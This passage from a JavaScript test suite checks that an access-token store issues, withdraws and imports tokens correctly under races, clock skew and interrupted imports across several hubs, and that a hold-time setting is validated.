    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const t0 = Date.parse('2026-12-10T10:00:00Z')
    let release; const step3 = new Promise((r) => { release = r })
    let marking = false, saw = false
    const A = new TokenBook({ storage: hooked(real, { 'token_names.update': async (a, run) => { if (a[2].stored === true && !marking) { marking = true; await step3 } return run() } }), now: () => new Date(t0) })
    const B = new TokenBook({ storage: hooked(real, { 'tokens.get': async (a, run) => { const r = await run(); if (!saw && r && !r.revokedAt) { saw = true; release(); await new Promise((z) => setTimeout(z, 30)) } return r } }), now: () => new Date(t0 + 90_000), log: () => {} })
    const pa = A.issue({ name: 'ci', role: 'filer' }).catch((e) => e)
    await new Promise((z) => setTimeout(z, 30))
    const [a, b] = await Promise.all([pa, B.issue({ name: 'ci', role: 'filer' }).catch((e) => e)])
    assert.equal(saw, true)
    const check = new TokenBook({ storage: real })
    for (const x of [a, b]) if (!(x instanceof Error)) assert.ok(await check.check(x.token), 'a token shown is accepted')
    assert.equal((await liveCalled(real, 'ci')).length, 1)
  })

  test(`${kind}: review 3 (S1f): issues and withdrawals racing on three hubs, one clock 90 s ahead: one live per name, every token shown accepted`, async (t) => {
    const jitter = () => new Promise((z) => setTimeout(z, Math.random() * 3))
    const hooks = Object.fromEntries(['tokens', 'token_names'].flatMap((c) => ['get', 'insert', 'update', 'find'].map((op) => [`${c}.${op}`, async (a, run) => { await jitter(); const r = await run(); await jitter(); return r }])))
    for (let round = 0; round < (kind === 'memory' ? 60 : 8); round++) {
      const real = await openKind()
      const base = Date.parse('2026-12-10T10:00:00Z')
      const books = [0, 0, 90_000].map((skew) => new TokenBook({ storage: hooked(real, hooks), now: () => new Date(base + skew + (Date.now() % 1000)), log: () => {} }))
      const shown = new Map(), withdrawn = new Set()
      await Promise.all(Array.from({ length: 8 }, (_, i) => {
        const b = books[(i * 7 + round) % 3], name = i % 4 ? 'ci' : 'CI'
        return i % 3 ? b.issue({ name, role: 'filer' }).then((x) => shown.set(x.entry.id, x.token), () => {}) : b.revoke(name).then((x) => withdrawn.add(x.id), () => {})
      }))
      assert.ok((await liveCalled(real, 'ci')).length <= 1, `round ${round}: two live`)
      const check = new TokenBook({ storage: real })
      for (const [id, token] of shown) assert.equal(!!(await check.check(token)), !withdrawn.has(id), `round ${round}: token ${id}`)
      await real.close({ drop: true })
    }
  })

  test(`${kind}: review 3 (S1f): an import cut off, or met by an issue of the same name, never leaves two live tokens; its note says what came in`, async (t) => {
    const { StorageError } = await import('../src/storage/index.mjs')
    for (const how of ['cut off', 'an issue meanwhile']) {
      const real = await openKind(); t.after(() => real.close({ drop: true }))
      const dir = mkdtempSync(join(DIR, 'imp3-')), file = join(dir, 'tokens.json')
      const old = oldToken('0123456789ab'), other = oldToken('0123456789ac', 'Kim')
      writeFileSync(file, JSON.stringify({ version: 1, tokens: [old.entry, other.entry] }))
      const B = new TokenBook({ storage: real })
      if (how === 'cut off') {
        let n = 0
        await importTokens({ storage: hooked(real, { 'tokens.insert': async (a, run) => { if (a[0].name === 'ci' && n++ === 0) throw new StorageError('down', 'connection reset'); return run() } }), file }).catch(() => {})
        await B.issue({ name: 'ci', role: 'filer' }).catch(() => {})
      } else {
        let done = false
        await importTokens({ storage: hooked(real, { 'token_names.get': async (a, run) => { if (!done) { done = true; await B.issue({ name: 'ci', role: 'filer' }) } return run() } }), file }).catch(() => {})
      }
      const again = await importTokens({ storage: real, file }).catch((e) => e)
      assert.equal((await liveCalled(real, 'ci')).length, 1, how)
      assert.ok(await B.check(other.token), `${how}: the token whose name was free came in`)
      if (!(await B.check(old.token))) { // ci went to the other hub's issue: the file stays, the note says which came in and which did not
        assert.ok(existsSync(file), how)
        const note = await B.importNote()
        assert.match(note, /Kim/); assert.match(note, /ci/)
        assert.ok(!(again instanceof Error) && again.skipped, how)
      }
    }
  })

  test(`${kind}: review 3 (S1f): a live token no reservation names (a refused issue whose clean-up failed) is withdrawn by the next issue of its name, and named plainly by a withdrawal`, async (t) => {
    const storage = await openKind(); t.after(() => storage.close({ drop: true }))
    const logged = []
    const book = new TokenBook({ storage, log: (m) => logged.push(m) })
    const tokens = storage.collection('tokens')
    const orphan = oldToken('aaaaaaaaaaaa', 'bot').entry
    await tokens.insert({ ...orphan, n: 1 })
    const held = await book.issue({ name: 'bot', role: 'filer' })
    assert.ok((await tokens.get('aaaaaaaaaaaa')).revokedAt)
    assert.ok(logged.some((m) => /aaaaaaaaaaaa/.test(m)))
    assert.deepEqual((await liveCalled(storage, 'bot')).map((x) => x.id), [held.entry.id])
    // and a withdrawal by name, meeting one: it says which holds the name and which is the orphan
    await tokens.insert({ ...oldToken('bbbbbbbbbbbb', 'bot').entry, n: 2 })
    await assert.rejects(book.revoke('bot'), (e) => e.message.includes(`${held.entry.id} holds the name`) && /bbbbbbbbbbbb.*never shown/.test(e.message))
  })
}

// ---- S1f review 4 (2026-12-10): the token import ----
for (const [kind, openKind] of storageKinds(DIR)) {
  const fileOf = (tokens) => { const dir = mkdtempSync(join(DIR, 'imp4-')), file = join(dir, 'tokens.json'); writeFileSync(file, JSON.stringify({ version: 1, tokens })); return file }

  test(`${kind}: review 4 (S1f): two imports of one file at once never withdraw the token its user holds`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const old = oldToken('0123456789ab')
    const f1 = fileOf([old.entry]), f2 = fileOf([old.entry])
    let release; const held = new Promise((r) => { release = r })
    const pB = importTokens({ storage: hooked(real, { 'token_names.update': async (a, run) => { if (a[2]?.stored === true) await held; return run() } }), file: f2 })
    await new Promise((z) => setTimeout(z, 30))
    const rA = await importTokens({ storage: real, file: f1 })
    release()
    const rB = await pB
    assert.ok(await new TokenBook({ storage: real }).check(old.token), 'the user\'s token is accepted')
    assert.equal(rA.skipped, undefined); assert.equal(rB.skipped, undefined)
    assert.equal((await liveCalled(real, 'ci')).length, 1)
  })

  test(`${kind}: review 4/5 (S1f): an import's reservation taken over by a hub whose clock is ahead: the issue stands, the import's copy stays inert and is said`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const old = oldToken('0123456789ab')
    const file = fileOf([old.entry])
    let atStep3, release; const reached = new Promise((r) => { atStep3 = r }), go = new Promise((r) => { release = r })
    const imp = importTokens({ storage: hooked(real, { 'token_names.update': async (a, run) => { if (a[2]?.stored === true) { atStep3(); await go } return run() } }), file, now: () => new Date(Date.now() - 120_000) })
    await reached
    const other = new TokenBook({ storage: real, now: () => new Date(Date.now() + 16 * 60_000), log: () => {} }) // past the import's 15-minute hold
    const x = await other.issue({ name: 'ci', role: 'filer' })
    release()
    assert.match((await imp).skipped, /another hub took its name meanwhile/)
    assert.equal(await other.check(old.token), null)
    assert.ok(await other.check(x.token))
    assert.equal((await real.collection('tokens').get(old.entry.id)).revokedAt, null) // inert, not withdrawn: a run again can bring it in
    assert.equal((await other.list()).find((e) => e.id === old.entry.id).pending, true)
  })

  test(`${kind}: review 4 (S1f): an import whose name is taken meanwhile leaves no copy of the token; once freed, a run again brings it in`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const old = oldToken('0123456789ab'), kim = oldToken('0123456789ac', 'Kim')
    const file = fileOf([old.entry, kim.entry])
    const B = new TokenBook({ storage: real })
    let taken = false
    const r1 = await importTokens({ file, storage: hooked(real, { 'token_names.update': async (a, run) => {
      if (a[2]?.stored === true && a[2].token === old.entry.id && !taken) { // another hub takes the name over first (its reservation left behind, say)
        taken = true
        const r = await real.collection('token_names').get(a[0]); const { v, ...body } = r
        await real.collection('token_names').update(a[0], v, { ...body, token: 'ffffffffffff', at: new Date().toISOString(), stored: false, imported: false })
      }
      return run()
    } }) })
    assert.match(r1.skipped, /ci \(0123456789ab\): another hub took its name meanwhile/)
    assert.equal(r1.imported, 1) // Kim only: the ci copy stays pending, never held
    assert.equal((await real.collection('tokens').get(old.entry.id))?.held, false)
    assert.equal(await B.check(old.token), null)
    assert.match(await B.importNote(), /0123456789ac|Kim/)
    // the name freed (its holder gone), the import run again brings ci in
    await new Promise((z) => setTimeout(z, 5))
    const r2 = await importTokens({ storage: real, file, now: () => new Date(Date.now() + 61_000) })
    assert.deepEqual(r2, { imported: 1 })
    assert.ok(await B.check(old.token)); assert.ok(await B.check(kim.token))
    assert.equal(await B.importNote(), null)
  })

  test(`${kind}: review 4 (S1f): a token the file says live but the storage has withdrawn is said, and the file left`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const old = oldToken('0123456789ab')
    const file = fileOf([old.entry])
    assert.deepEqual(await importTokens({ storage: real, file }), { imported: 1 })
    const book = new TokenBook({ storage: real })
    await book.revoke('ci')
    writeFileSync(file, readFileSync(`${file}.imported`)) // the file put back
    const r = await importTokens({ storage: real, file })
    assert.match(r.skipped, /withdrawn in the storage/)
    assert.ok(existsSync(file))
    assert.match(await book.importNote(), /withdrawn in the storage.*issue a new one/i)
    assert.equal(await book.check(old.token), null)
  })

  test(`${kind}: review 4 (S1f): an id another token holds (another hash) is said, its name's reservation left as it is`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const old = oldToken('0123456789ab')
    await real.collection('tokens').insert({ ...oldToken('0123456789ab', 'Other').entry, hash: 'e'.repeat(64), n: 1 })
    const before = await real.collection('token_names').find({})
    const r = await importTokens({ storage: real, file: fileOf([old.entry]) })
    assert.match(r.skipped, /another token has its id/); assert.equal(r.imported, 0)
    assert.deepEqual(await real.collection('token_names').find({}), before)
  })

  test(`${kind}: review 4 (S1f): a withdrawal that landed is answered as done even when freeing the name fails (said in the log)`, async (t) => {
    const { StorageError } = await import('../src/storage/index.mjs')
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const logged = []
    await new TokenBook({ storage: real }).issue({ name: 'Sam', role: 'filer' })
    const book = new TokenBook({ storage: hooked(real, { 'token_names.update': async () => { throw new StorageError('down', 'connection reset') } }), log: (m) => logged.push(m) })
    const out = await book.revoke('Sam')
    assert.ok(out.revokedAt)
    assert.ok(logged.some((m) => /Sam/.test(m) && /connection reset/.test(m)), logged.join('\n'))
  })

  test(`${kind}: review 4/5 (S1f): a pending copy an import left (cut off) under a name another token holds stays inert: never accepted, never swept`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const old = oldToken('0123456789ab')
    const B = new TokenBook({ storage: real, log: () => {} })
    const other = await B.issue({ name: 'ci', role: 'filer' })
    await real.collection('tokens').insert({ ...old.entry, n: 99, held: false }) // stored by an import cut off, its name never held
    const r = await importTokens({ storage: real, file: fileOf([old.entry]) })
    assert.match(r.skipped, /another live token holds its name/)
    assert.equal(await B.check(old.token), null); assert.equal(await B.live(old.entry.id), false)
    assert.deepEqual((await liveCalled(real, 'ci')).filter((x) => x.held !== false).map((x) => x.id), [other.entry.id])
    await B.revoke(other.entry.id); await B.issue({ name: 'ci', role: 'filer' }) // an issue's sweep leaves the pending copy alone
    assert.equal((await real.collection('tokens').get(old.entry.id)).revokedAt, null)
  })
}

// ---- S1f review 5 (2026-12-10): the import's clean-up ----
for (const [kind, openKind] of storageKinds(DIR)) {
  const fileOf = (tokens) => { const dir = mkdtempSync(join(DIR, 'imp5-')), file = join(dir, 'tokens.json'); writeFileSync(file, JSON.stringify({ version: 1, tokens })); return file }

  test(`${kind}: review 5 (S1f): an import that left a token out while a second import counted it in never loses it, nor reports it left out (p11)`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const old = oldToken('0123456789ab')
    const book = new TokenBook({ storage: real, log: () => {} })
    const X = await book.issue({ name: 'ci', role: 'filer' })
    await real.collection('tokens').insert({ ...old.entry, n: 99, held: false }) // a copy an earlier run left pending
    const file = fileOf([old.entry])
    let paused, go; const atEnd = new Promise((r) => { paused = r }), resume = new Promise((r) => { go = r })
    // A: sees X holding ci, leaves the token out; pauses before it reports (its note)
    const pA = importTokens({ storage: hooked(real, { 'imports.get': async (a, run) => { paused(); await resume; return run() } }), file })
    await atEnd
    await book.revoke(X.entry.id)
    const rB = await importTokens({ storage: real, file }) // the name free: B counts it in, renames the file
    assert.deepEqual(rB, { imported: 1 })
    assert.ok(await book.check(old.token))
    go()
    const rA = await pA
    assert.ok(await book.check(old.token), 'still accepted after A')
    assert.equal(rA.skipped, undefined, JSON.stringify(rA))
    assert.equal(await book.importNote(), null)
  })

  test(`${kind}: review 5 (S1f): a copy stored after another hub took its name stays inert; a second import counts it in once the name is free (p12)`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const old = oldToken('0123456789ab')
    const file = fileOf([old.entry])
    const book = new TokenBook({ storage: real, log: () => {} })
    const ahead = new TokenBook({ storage: real, now: () => new Date(Date.now() + 16 * 60_000), log: () => {} }) // past the import's hold
    let atStore, goStore; const reached = new Promise((r) => { atStore = r }), go = new Promise((r) => { goStore = r })
    let Y
    const pA = importTokens({ storage: hooked(real, { 'tokens.insert': async (a, run) => { if (a[0].id === old.entry.id) { atStore(); await go } return run() } }), file })
    await reached
    Y = await ahead.issue({ name: 'ci', role: 'filer' }) // takes the import's reservation over before the copy is stored
    goStore()
    const rA = await pA
    assert.match(rA.skipped, /took its name meanwhile/)
    assert.equal(await book.check(old.token), null)
    await book.revoke(Y.entry.id)
    assert.deepEqual(await importTokens({ storage: real, file }), { imported: 1 })
    assert.ok(await book.check(old.token))
  })

  test(`${kind}: review 5 (S1f): counting a copy in confirms it is there and live; one withdrawn meanwhile is said`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const old = oldToken('0123456789ab')
    const book = new TokenBook({ storage: real, log: () => {} })
    let once = true
    const r = await importTokens({ file: fileOf([old.entry]), storage: hooked(real, { 'token_names.update': async (a, run) => {
      const out = await run()
      if (once && a[2]?.stored === true) { once = false; await book.revoke(old.entry.id).catch(() => {}); const d = await real.collection('tokens').get(old.entry.id); const { v, ...b } = d; await real.collection('tokens').update(d.id, v, { ...b, revokedAt: new Date().toISOString() }) }
      return out
    } }) })
    assert.match(r.skipped, /withdrawn in the storage/)
    assert.equal(await book.check(old.token), null)
  })

  test(`${kind}: review 5 (S1f): token documents are never removed by the import`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const old = oldToken('0123456789ab')
    const B = new TokenBook({ storage: real, log: () => {} })
    await B.issue({ name: 'ci', role: 'filer' })
    let removed = 0
    await importTokens({ storage: hooked(real, { 'tokens.remove': async (a, run) => { removed++; return run() } }), file: fileOf([old.entry]) })
    assert.equal(removed, 0)
  })

  test(`${kind}: review 5 (S1f): a withdrawal whose answer is lost is reported done when it landed; several live by name: an import's copy is named as such`, async (t) => {
    const { StorageError } = await import('../src/storage/index.mjs')
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const issued = await new TokenBook({ storage: real }).issue({ name: 'Sam', role: 'filer' })
    let once = true
    const book = new TokenBook({ storage: hooked(real, { 'tokens.update': async (a, run) => { const r = await run(); if (once) { once = false; throw new StorageError('down', 'lost reply') } return r } }), log: () => {} })
    assert.ok((await book.revoke('Sam')).revokedAt)
    assert.equal(await book.check(issued.token), null)
    const plain = new TokenBook({ storage: real, log: () => {} })
    const held = await plain.issue({ name: 'bot', role: 'filer' })
    await real.collection('tokens').insert({ ...oldToken('bbbbbbbbbbbb', 'bot').entry, n: 9 })
    await assert.rejects(plain.revoke('bot'), (e) => e.message.includes(`${held.entry.id} holds the name`) && /bbbbbbbbbbbb.*(imported|import)/.test(e.message))
  })
}

// ---- S1f review 6 (2026-12-10): an import's reservation holds its name longer; plainer words ----
for (const [kind, openKind] of storageKinds(DIR)) {
  const fileOf = (tokens) => { const dir = mkdtempSync(join(DIR, 'imp6-')), file = join(dir, 'tokens.json'); writeFileSync(file, JSON.stringify({ version: 1, tokens })); return file }
  // an import cut off between its steps 2 and 3: the copy stored inert, the reservation the import's, not marked
  const cutOff = async (real, old) => {
    const boom = () => { throw Object.assign(new Error('hub killed'), { code: 'down' }) }
    await assert.rejects(importTokens({ storage: hooked(real, { 'token_names.update': async (a, run) => (a[2]?.stored ? boom() : run()) }), file: fileOf([old.entry]) }))
  }

  test(`${kind}: review 6 (S1f): an import's reservation holds its name 15 minutes (not one); the refusal says it is an imported old token, by id`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const old = oldToken('0123456789ab')
    await cutOff(real, old)
    const ahead = (ms) => new TokenBook({ storage: real, now: () => new Date(Date.now() + ms), log: () => {} })
    await assert.rejects(ahead(5 * 60_000).issue({ name: 'ci', role: 'filer' }), (e) => /imported old token not yet in force/.test(e.message) && e.message.includes('0123456789ab') && /withdrawing it withdraws the user's old token/.test(e.message))
    const x = await ahead(16 * 60_000).issue({ name: 'ci', role: 'filer' })
    assert.ok(await ahead(0).check(x.token))
    assert.equal((await real.collection('tokens').get(old.entry.id)).revokedAt, null) // inert, left alone
  })

  test(`${kind}: review 6/7 (S1f): the import hold is the importing hub's setting, kept on its reservation: every hub respects it`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const old = oldToken('0123456789ab')
    const boom = () => { throw Object.assign(new Error('hub killed'), { code: 'down' }) }
    await assert.rejects(importTokens({ importHoldMs: 4 * 60_000, storage: hooked(real, { 'token_names.update': async (a, run) => (a[2]?.stored ? boom() : run()) }), file: fileOf([old.entry]) }))
    assert.equal((await real.collection('token_names').get('name_6369')).hold, 4 * 60_000)
    const at = (ms) => new TokenBook({ storage: real, now: () => new Date(Date.now() + ms), log: () => {} })
    await assert.rejects(at(3 * 60_000).issue({ name: 'ci', role: 'filer' }), /imported old token/)
    assert.ok(await at(5 * 60_000).issue({ name: 'ci', role: 'filer' }))
    assert.match(readFileSync(new URL('../../.env.example', import.meta.url), 'utf8'), /GOBLIN_TOKEN_IMPORT_HOLD_MINUTES/)
  })

  test(`${kind}: review 6 (S1f): a copy withdrawn mid-import is said withdrawn; the note says to withdraw a left-out one by id if it should not come back`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const old = oldToken('0123456789ab'), kim = oldToken('0123456789ac', 'Kim')
    const book = new TokenBook({ storage: real, log: () => {} })
    // withdrawn by id after step 2, before step 3: its withdrawal frees the name, so step 3's compare-and-set fails
    const r = await importTokens({ file: fileOf([old.entry]), storage: hooked(real, { 'token_names.update': async (a, run) => { if (a[2]?.stored === true) await book.revoke(old.entry.id); return run() } }) })
    assert.match(r.skipped, /0123456789ab\): withdrawn in the storage/)
    const X = await book.issue({ name: 'Kim', role: 'filer' })
    await importTokens({ storage: real, file: fileOf([kim.entry]) })
    assert.match(await book.importNote(), /withdraw the left-out one by its id if it should not come back/)
    assert.ok(X)
  })
}

// ---- S1f review 7 (2026-12-10): an import cut off before its copy; the hold setting checked at the start ----
for (const [kind, openKind] of storageKinds(DIR)) {
  const fileOf = (tokens) => { const dir = mkdtempSync(join(DIR, 'imp7-')), file = join(dir, 'tokens.json'); writeFileSync(file, JSON.stringify({ version: 1, tokens })); return file }
  const cutAfterStep1 = async (real, old, file) => {
    const boom = () => { throw Object.assign(new Error('hub killed'), { code: 'down' }) }
    await assert.rejects(importTokens({ storage: hooked(real, { 'tokens.insert': async () => boom() }), file }))
  }

  test(`${kind}: review 7 (S1f): an import cut off before its copy: the refusal says to restart that hub; withdrawing the id withdraws the old token for good`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const old = oldToken('0123456789ab'), file = fileOf([old.entry])
    await cutAfterStep1(real, old, file)
    const book = new TokenBook({ storage: real, log: () => {} })
    await assert.rejects(book.issue({ name: 'ci', role: 'filer' }), (e) => e.message.includes('0123456789ab') && /import was cut off before the old token was copied: restart that hub, or run `bin\/hub.mjs token list` on it, and the import finishes/.test(e.message))
    const w = await book.revoke(old.entry.id)
    assert.equal(w.id, old.entry.id); assert.ok(w.revokedAt)
    assert.ok(await book.issue({ name: 'ci', role: 'filer' })) // the name free at once
    const r = await importTokens({ storage: real, file })
    assert.match(r.skipped, /0123456789ab\): withdrawn in the storage/)
    assert.equal(await book.check(old.token), null)
    assert.equal((await book.list()).find((x) => x.id === old.entry.id).revokedAt, w.revokedAt)
  })

  test(`${kind}: review 7 (S1f): withdrawing the id while the import copies it: one of the two lands first, the old token never in force after`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const old = oldToken('0123456789ab'), file = fileOf([old.entry])
    await cutAfterStep1(real, old, file)
    const book = new TokenBook({ storage: real, log: () => {} })
    let once = true
    const r = await importTokens({ file, storage: hooked(real, { 'tokens.insert': async (a, run) => { if (once && a[0].id === old.entry.id) { once = false; await book.revoke(old.entry.id) } return run() } }) })
    assert.match(r.skipped, /withdrawn in the storage/)
    assert.equal(await book.check(old.token), null)
    // and the other order: the copy lands, then the withdrawal finds it
    const real2 = await openKind(); t.after(() => real2.close({ drop: true }))
    const file2 = fileOf([old.entry])
    await cutAfterStep1(real2, old, file2)
    const book2 = new TokenBook({ storage: real2, log: () => {} })
    let w
    const r2 = await importTokens({ file: file2, storage: hooked(real2, { 'tokens.insert': async (a, run) => { const out = await run(); if (a[0].id === old.entry.id) w = await book2.revoke(old.entry.id); return out } }) })
    assert.ok(w.revokedAt); assert.match(r2.skipped, /withdrawn in the storage/)
    assert.equal(await book2.check(old.token), null)
  })
}

test('review 7 (S1f): GOBLIN_TOKEN_IMPORT_HOLD_MINUTES: whole minutes, else a settings error; bin/hub.mjs stops at the start', async () => {
  const { importHoldFromEnv } = await import('../src/tokens.mjs')
  assert.equal(importHoldFromEnv({}), 15 * 60_000)
  assert.equal(importHoldFromEnv({ GOBLIN_TOKEN_IMPORT_HOLD_MINUTES: '20' }), 20 * 60_000)
  for (const bad of ['15m', '0', '1.5', '-3', '99999999', 'x']) assert.throws(() => importHoldFromEnv({ GOBLIN_TOKEN_IMPORT_HOLD_MINUTES: bad }), (e) => e.code === 'settings' && /GOBLIN_TOKEN_IMPORT_HOLD_MINUTES/.test(e.message), bad)
  const state = mkdtempSync(join(DIR, 'cli7-'))
  const env = { PATH: process.env.PATH, HOME: state, GOBLIN_VOICE_ENV: join(state, 'no.env'), GOBLIN_VOICE_STATE_DIR: state, GOBLIN_TOKEN_IMPORT_HOLD_MINUTES: '15m' }
  const out = await new Promise((res) => { const k = spawn(process.execPath, [fileURLToPath(new URL('../bin/hub.mjs', import.meta.url)), 'token', 'list'], { env }); let e = ''; k.stderr.on('data', (d) => { e += d }); k.on('close', (code) => res({ code, e })) })
  assert.notEqual(out.code, 0); assert.match(out.e, /GOBLIN_TOKEN_IMPORT_HOLD_MINUTES/)
  assert.equal(existsSync(join(state, 'devteam', 'store')), false) // stopped before the storage
})

test('review 8 (S1f): bin/hub.mjs checks the import hold only for the token commands (project ones run with a bad one)', async () => {
  const state = mkdtempSync(join(DIR, 'cli8-'))
  const env = { PATH: process.env.PATH, HOME: state, GOBLIN_VOICE_ENV: join(state, 'no.env'), GOBLIN_VOICE_STATE_DIR: state, GOBLIN_TOKEN_IMPORT_HOLD_MINUTES: '15m' }
  const out = await new Promise((res) => { const k = spawn(process.execPath, [fileURLToPath(new URL('../bin/hub.mjs', import.meta.url)), 'project', 'list'], { env }); let o = ''; k.stdout.on('data', (d) => { o += d }); k.on('close', (code) => res({ code, o })) })
  assert.equal(out.code, 0); assert.match(out.o, /No project takes requests yet/)
})

// ---- PR #1 review (2026-12-10): the sweep after an issue withdraws only real orphans ----
for (const [kind, openKind] of storageKinds(DIR)) {
  test(`${kind}: PR 1 (S1f): an issue paused before its sweep, its token withdrawn and the name issued again: the sweep leaves the new holder`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    let paused, go; const atSweep = new Promise((r) => { paused = r }), resume = new Promise((r) => { go = r })
    const slow = new TokenBook({ storage: hooked(real, { 'tokens.find': async (a, run) => { paused(); await resume; return run() } }), log: () => {} })
    const owner = new TokenBook({ storage: real, log: () => {} })
    const pA = slow.issue({ name: 'ci', role: 'filer' })
    await atSweep
    const A = (await owner.list()).find((x) => x.name === 'ci')
    await owner.revoke(A.id)
    const B = await owner.issue({ name: 'ci', role: 'filer' })
    go()
    await pA
    assert.ok(await owner.check(B.token), 'the new holder is still live')
    assert.equal((await real.collection('token_names').get('name_6369')).token, B.entry.id)
  })

  test(`${kind}: PR 1 (S1f): an issue paused before its sweep and then withdrawn (the name freed) still withdraws a real orphan`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    await real.collection('tokens').insert({ ...oldToken('dddddddddddd').entry, n: 1 }) // live, no reservation names it
    let paused, go; const atSweep = new Promise((r) => { paused = r }), resume = new Promise((r) => { go = r })
    const slow = new TokenBook({ storage: hooked(real, { 'tokens.find': async (a, run) => { paused(); await resume; return run() } }), log: () => {} })
    const owner = new TokenBook({ storage: real, log: () => {} })
    const pA = slow.issue({ name: 'ci', role: 'filer' })
    await atSweep
    const A = (await real.collection('tokens').find({})).find((x) => x.id !== 'dddddddddddd')
    await owner.revoke(A.id)
    go(); await pA
    assert.ok((await real.collection('tokens').get('dddddddddddd')).revokedAt, 'the orphan withdrawn')
    assert.equal(await owner.check(oldToken('dddddddddddd').token), null)
  })

  test(`${kind}: PR 1 (S1f): the sweep still withdraws a live token of the name that no reservation names`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const lines = []
    const book = new TokenBook({ storage: real, log: (m) => lines.push(m) })
    await real.collection('tokens').insert({ ...oldToken('dddddddddddd').entry, n: 1 }) // live, no reservation: an orphan
    const x = await book.issue({ name: 'ci', role: 'filer' })
    assert.ok((await real.collection('tokens').get('dddddddddddd')).revokedAt)
    assert.ok(await book.check(x.token))
    assert.match(lines.join('\n'), /withdrew the token dddddddddddd/)
  })
}
